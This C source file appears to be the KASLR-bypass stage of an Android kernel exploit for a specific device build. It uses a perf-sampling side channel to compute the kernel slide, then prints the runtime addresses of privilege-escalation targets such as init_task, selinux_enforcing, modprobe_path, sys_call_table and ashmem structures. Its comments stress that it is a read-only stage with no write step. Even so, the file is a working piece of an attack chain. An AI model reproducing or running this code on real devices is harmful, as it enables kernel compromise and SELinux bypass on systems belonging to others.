/* Y75 38.21.9 RO-only payload (Gate 5). No write stage reachable.
 * Stages: perf slide (match2.py-style) + print slid runtime addresses of candidate data symbols.
 * No pselect waiter write, no cred/selinux/mm patch, no device interaction beyond perf sampling. */
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <sys/utsname.h>
#include <string.h>
#include "offset.h"

int y75_perf_slide(uint64_t *out_slide);

static void show(const char *name, uint64_t static_va, uint64_t slide) {
  printf("  %-28s static=%016llx runtime=%016llx\n", name,
         (unsigned long long)static_va, (unsigned long long)(static_va + slide));
}

int main(int argc, char **argv) {
  (void)argc; (void)argv;
  struct utsname u;
  if (uname(&u) == 0) {
    printf("uname: %s %s %s\n", u.sysname, u.release, u.version);
    if (strcmp(u.release, GUARD_KERNEL_RELEASE) != 0)
      printf("guard: release mismatch want=%s got=%s (continuing in RO diagnostic mode)\n", GUARD_KERNEL_RELEASE, u.release);
    if (strstr(u.version, GUARD_BUILD_SUBSTR) == NULL)
      printf("guard: build substring missing want='%s'\n", GUARD_BUILD_SUBSTR);
  }
  printf("Y75 RO payload (Gate 5) build=%s\n", BUILD_VARIANT_LABEL);
  printf("KIMAGE_TEXT_BASE=%016llx\n", (unsigned long long)KIMAGE_TEXT_BASE);
  printf("NOTE: RO build only. No write stage reachable. No cred/selinux/mm/pgd writes.\n");

  uint64_t slide = 0;
  int r = y75_perf_slide(&slide);
  if (r != 0) {
    printf("slide failed ret=%d (no kernel write attempted)\n", r);
    return 1;
  }
  printf("KASLR slide=0x%llx runtime_text_base=%016llx\n",
         (unsigned long long)slide, (unsigned long long)(KIMAGE_TEXT_BASE + slide));

  printf("candidate symbol runtime addresses (computed = static + slide; NOT read from kernel memory):\n");
  show("init_task", INIT_TASK, slide);
  show("init_mm", INIT_MM, slide);
  show("selinux_state", SELINUX_STATE, slide);
  show("selinux_enforcing(va)", SELINUX_ENFORCING_VA, slide);
  show("modprobe_path", MODPROBE_PATH, slide);
  show("sys_call_table", SYS_CALL_TABLE, slide);
  show("kmalloc_caches", KMALLOC_CACHES, slide);
  show("fair_sched_class", FAIR_SCHED_CLASS, slide);
  show("futex_lock_pi", FUTEX_LOCK_PI, slide);
  show("ashmem_misc", ASHMEM_MISC, slide);
  show("ashmem_fops", ASHMEM_FOPS, slide);
  show("ashmem_ioctl", ASHMEM_IOCTL, slide);
  show("generic_file_splice_read", GENERIC_FILE_SPLICE_READ, slide);
  printf("done (RO)\n");
  return 0;
}
